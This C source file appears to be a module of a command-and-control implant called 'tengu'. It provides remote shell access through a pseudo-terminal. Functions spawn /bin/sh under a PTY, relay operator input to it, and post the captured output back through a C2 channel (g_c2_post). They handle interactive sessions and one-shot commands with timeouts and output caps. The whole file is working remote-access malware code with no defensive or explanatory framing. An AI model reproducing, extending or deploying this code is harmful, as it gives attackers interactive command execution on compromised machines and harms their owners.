#define _GNU_SOURCE
#include <stdlib.h>
#include <string.h>
#include <stdio.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <signal.h>
#include <poll.h>
#include <sys/ioctl.h>
#include <sys/wait.h>
#include <termios.h>
#include <time.h>

#include "tengu.h"

#define PTY_INTERACTIVE_POLL_MS  500
#define PTY_INTERACTIVE_MAX_OUT  (256 * 1024)
#define SHELL_PTY_MAX_MS         120000
#define SHELL_PTY_MAX_OUT        (2 * 1024 * 1024)

typedef struct {
    int    active;
    int    master;
    pid_t  pid;
} PtySession;

static PtySession g_pty = {0};

int pty_session_active(void)
{
    return g_pty.active && g_pty.master >= 0;
}

int tengu_pty_spawn(const char* cmd, pid_t* out_pid)
{
    int master = posix_openpt(O_RDWR | O_NOCTTY);
    if ( master < 0 )
        return -1;
    if ( grantpt(master) != 0 || unlockpt(master) != 0 ) {
        close(master);
        return -1;
    }

    char* slname = ptsname(master);
    if ( !slname ) {
        close(master);
        return -1;
    }

    int slave = open(slname, O_RDWR | O_NOCTTY);
    if ( slave < 0 ) {
        close(master);
        return -1;
    }

    pid_t pid = fork();
    if ( pid < 0 ) {
        close(master);
        close(slave);
        return -1;
    }

    if ( pid == 0 ) {
        close(master);
        setsid();
        ioctl(slave, TIOCSCTTY, 0);

        struct winsize ws;
        memset(&ws, 0, sizeof(ws));
        ws.ws_row = 24;
        ws.ws_col = 120;
        ioctl(slave, TIOCSWINSZ, &ws);

        dup2(slave, 0);
        dup2(slave, 1);
        dup2(slave, 2);
        if ( slave > 2 )
            close(slave);

        setenv("TERM", "xterm", 1);
        execl("/bin/sh", "sh", "-c", cmd, (char*)NULL);
        _exit(127);
    }

    close(slave);
    *out_pid = pid;
    return master;
}

static void pty_append(char** out, size_t* len, const char* data, size_t n,
                       size_t max_out, int* truncated)
{
    if ( *truncated || n == 0 )
        return;
    if ( *len + n > max_out ) {
        n = max_out - *len;
        *truncated = 1;
    }
    if ( n == 0 )
        return;

    char* p = realloc(*out, *len + n + 1);
    if ( !p ) {
        *truncated = 1;
        return;
    }
    *out = p;
    memcpy(*out + *len, data, n);
    *len += n;
    (*out)[*len] = '\0';
}

static void pty_normalize_cr(char** out, size_t* len)
{
    if ( !out || !*out || *len == 0 )
        return;

    size_t w = 0;
    for ( size_t r = 0; r < *len; r++ ) {
        if ( (*out)[r] == '\r' ) {
            if ( r + 1 < *len && (*out)[r + 1] == '\n' )
                continue;
            (*out)[w++] = '\n';
        } else {
            (*out)[w++] = (*out)[r];
        }
    }
    *len = w;
    (*out)[*len] = '\0';
}

static int session_child_exited(pid_t pid)
{
    int status = 0;
    if ( waitpid(pid, &status, WNOHANG) == pid )
        return 1;
    return 0;
}

static void pty_session_close(void)
{
    if ( g_pty.master >= 0 ) {
        close(g_pty.master);
        g_pty.master = -1;
    }
    if ( g_pty.pid > 0 ) {
        kill(-g_pty.pid, SIGKILL);
        kill(g_pty.pid, SIGKILL);
        waitpid(g_pty.pid, NULL, 0);
        g_pty.pid = -1;
    }
    g_pty.active = 0;
}

static char* pty_read_poll(int master, pid_t pid, int poll_ms, size_t max_out,
                            int* truncated, int* child_done)
{
    char*  out     = NULL;
    size_t out_len = 0;
    int    tr      = 0;

    struct pollfd pfd = { .fd = master, .events = POLLIN };
    poll(&pfd, 1, poll_ms > 0 ? poll_ms : 1);

    for (;;) {
        char tmp[4096];
        ssize_t n = read(master, tmp, sizeof(tmp));
        if ( n > 0 ) {
            pty_append(&out, &out_len, tmp, (size_t)n, max_out, &tr);
            continue;
        }
        if ( n == 0 || (n < 0 && errno != EAGAIN && errno != EWOULDBLOCK) )
            break;
        if ( n < 0 )
            break;
    }

    int exited = (pid > 0 && session_child_exited(pid));
    if ( exited ) {
        for (;;) {
            char tmp[4096];
            ssize_t n = read(master, tmp, sizeof(tmp));
            if ( n <= 0 )
                break;
            pty_append(&out, &out_len, tmp, (size_t)n, max_out, &tr);
        }
    }

    pty_normalize_cr(&out, &out_len);
    if ( truncated )
        *truncated = tr;
    if ( child_done )
        *child_done = exited;
    return out;
}

static void pty_reply(uint32_t req_id, uint32_t cmd, const char* msg)
{
    Buf* pkt = build_output_packet(req_id, cmd, msg ? msg : "");
    g_c2_post(pkt->data, pkt->size, NULL, NULL);
    buf_free(pkt);
}

void cmd_pty_start(uint32_t req_id, const char* cmdstr)
{
    if ( pty_session_active() ) {
        pty_reply(req_id, COMMAND_ERROR, "pty: session already active (pty stop first)");
        return;
    }

    const char* cmd = (cmdstr && cmdstr[0]) ? cmdstr : "/bin/sh";
    pid_t pid = -1;
    int master = tengu_pty_spawn(cmd, &pid);
    if ( master < 0 ) {
        pty_reply(req_id, COMMAND_ERROR, "pty: failed to spawn");
        return;
    }

    int flags = fcntl(master, F_GETFL, 0);
    if ( flags >= 0 )
        fcntl(master, F_SETFL, flags | O_NONBLOCK);

    g_pty.active = 1;
    g_pty.master = master;
    g_pty.pid    = pid;

    int tr = 0, child_done = 0;
    char* initial = pty_read_poll(master, pid, PTY_INTERACTIVE_POLL_MS,
                                  PTY_INTERACTIVE_MAX_OUT, &tr, &child_done);

    size_t pre = strlen("[pty] session started\n");
    size_t body_len = pre + (initial ? strlen(initial) : 0) + (tr ? 24 : 0) + 1;
    char* body = malloc(body_len);
    if ( !body ) {
        free(initial);
        pty_session_close();
        pty_reply(req_id, COMMAND_ERROR, "pty: out of memory");
        return;
    }

    snprintf(body, body_len, "[pty] session started\n%s%s",
             initial ? initial : "",
             tr ? "\n[pty] output truncated\n" : "");
    free(initial);

    if ( child_done ) {
        pty_session_close();
        strncat(body, "\n[pty] process exited\n", body_len - strlen(body) - 1);
    }

    pty_reply(req_id, COMMAND_OUTPUT, body);
    free(body);
}

void cmd_pty_send(uint32_t req_id, const char* input)
{
    if ( !pty_session_active() ) {
        pty_reply(req_id, COMMAND_ERROR, "pty: no active session (pty start first)");
        return;
    }

    if ( input ) {
        size_t n = strlen(input);
        ssize_t off = 0;
        while ( (size_t)off < n ) {
            ssize_t w = write(g_pty.master, input + off, n - (size_t)off);
            if ( w < 0 ) {
                if ( errno == EAGAIN || errno == EWOULDBLOCK )
                    continue;
                pty_session_close();
                pty_reply(req_id, COMMAND_ERROR, "pty: write failed");
                return;
            }
            off += w;
        }
    }

    int tr = 0, child_done = 0;
    char* out = pty_read_poll(g_pty.master, g_pty.pid, PTY_INTERACTIVE_POLL_MS,
                              PTY_INTERACTIVE_MAX_OUT, &tr, &child_done);

    if ( child_done ) {
        pty_session_close();
        size_t len = (out ? strlen(out) : 0) + 32;
        char* msg = malloc(len);
        if ( msg ) {
            snprintf(msg, len, "%s%s",
                     out ? out : "",
                     "\n[pty] process exited\n");
            free(out);
            pty_reply(req_id, COMMAND_OUTPUT, msg);
            free(msg);
        } else {
            pty_reply(req_id, COMMAND_OUTPUT, out ? out : "[pty] process exited\n");
            free(out);
        }
        return;
    }

    if ( tr && out ) {
        size_t len = strlen(out) + 24;
        char* msg = realloc(out, len);
        if ( msg ) {
            strcat(msg, "\n[pty] output truncated\n");
            pty_reply(req_id, COMMAND_OUTPUT, msg);
            free(msg);
            return;
        }
    }

    pty_reply(req_id, COMMAND_OUTPUT, out ? out : "");
    free(out);
}

void cmd_pty_stop(uint32_t req_id)
{
    if ( !pty_session_active() ) {
        pty_reply(req_id, COMMAND_ERROR, "pty: no active session");
        return;
    }

    pty_session_close();
    pty_reply(req_id, COMMAND_OUTPUT, "[pty] session stopped\n");
}

void cmd_shell(uint32_t req_id, const char* cmdstr)
{
    pid_t pid = -1;
    int   master = tengu_pty_spawn(cmdstr, &pid);
    if ( master < 0 ) {
        pty_reply(req_id, COMMAND_ERROR, "pty: failed to spawn");
        return;
    }

    int flags = fcntl(master, F_GETFL, 0);
    if ( flags >= 0 )
        fcntl(master, F_SETFL, flags | O_NONBLOCK);

    char*  out       = NULL;
    size_t out_len   = 0;
    int    truncated  = 0;
    int    child_dead = 0;
    int    timed_out  = 0;
    time_t t0         = time(NULL);

    while ( !child_dead && !timed_out ) {
        struct pollfd pfd = { .fd = master, .events = POLLIN };
        int pr = poll(&pfd, 1, 200);

        if ( pr > 0 && (pfd.revents & (POLLIN | POLLHUP | POLLERR)) ) {
            char tmp[4096];
            for (;;) {
                ssize_t n = read(master, tmp, sizeof(tmp));
                if ( n > 0 ) {
                    pty_append(&out, &out_len, tmp, (size_t)n, SHELL_PTY_MAX_OUT, &truncated);
                    continue;
                }
                if ( n == 0 || (n < 0 && errno != EAGAIN && errno != EWOULDBLOCK) )
                    child_dead = 1;
                break;
            }
        }

        if ( session_child_exited(pid) )
            child_dead = 1;

        if ( (time(NULL) - t0) * 1000 >= SHELL_PTY_MAX_MS )
            timed_out = 1;
    }

    for (;;) {
        char tmp[4096];
        ssize_t n = read(master, tmp, sizeof(tmp));
        if ( n > 0 )
            pty_append(&out, &out_len, tmp, (size_t)n, SHELL_PTY_MAX_OUT, &truncated);
        else
            break;
    }

    if ( !child_dead ) {
        kill(-pid, SIGKILL);
        kill(pid, SIGKILL);
        waitpid(pid, NULL, 0);
    }

    close(master);

    pty_normalize_cr(&out, &out_len);

    if ( timed_out ) {
        const char* m = "\n[pty] timed out after 120s\n";
        int ignore = 0;
        pty_append(&out, &out_len, m, strlen(m), SHELL_PTY_MAX_OUT, &ignore);
    }
    if ( truncated ) {
        const char* m = "\n[pty] output truncated\n";
        int ignore = 0;
        pty_append(&out, &out_len, m, strlen(m), SHELL_PTY_MAX_OUT, &ignore);
    }

    pty_reply(req_id, COMMAND_OUTPUT, out ? out : "");
    free(out);
}